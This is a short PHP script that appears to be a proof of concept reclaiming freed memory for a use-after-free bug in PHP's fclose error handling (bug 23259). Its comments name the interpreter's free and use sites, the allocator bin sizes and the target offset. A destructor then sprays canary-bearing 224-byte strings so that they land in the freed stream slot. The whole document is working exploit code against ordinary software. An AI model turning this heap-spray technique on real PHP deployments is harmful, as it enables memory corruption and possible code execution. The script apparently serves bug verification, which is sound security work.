<?php
// Reclaim for bug 23259: php_stream UAF in fclose error handling.
// free_site: pefree(stream) in _php_stream_free (streams.c:421)
// use_site: php_stream_error_operation_end_for_stream(stream) in zif_fclose (file.c:782)
//
// Strategy: fclose a socket stream whose context holds an object. After pefree(stream),
// zend_list_delete(context->res) triggers the context destructor, which runs
// Sprayer::__destruct — our spray window. The first bin-256 allocation reclaims
// the freed stream slot (Zend MM LIFO free list).
//
// sizeof(php_stream) = 216 → bin-224 (8.6 has bin 14=224). access_offset = 144.
// pack("x199") → zend_string_alloc(199) → emalloc(224) → bin-224. Canary at val[120].

$canary = hex2bin(getenv('RECLAIM_CANARY'));
$clen = strlen($canary);

class Sprayer {
    public static $canary;
    public static $clen;
    public static $hold = [];

    function __destruct() {
        $c = self::$canary;
        $n = self::$clen;
        for ($i = 0; $i < 200; $i++) {
            $s = pack("x199");
            for ($j = 0; $j < $n; $j++) {
                $s[120 + $j] = $c[$j];
            }
            self::$hold[] = $s;
        }
    }
}

Sprayer::$canary = $canary;
Sprayer::$clen = $clen;

$sprayer = new Sprayer();
$ctx = stream_context_create(["socket" => ["x" => $sprayer]]);
unset($sprayer);

$server = stream_socket_server(
    "tcp://127.0.0.1:0", $errno, $errstr,
    STREAM_SERVER_BIND | STREAM_SERVER_LISTEN, $ctx
);
unset($ctx);

fclose($server);
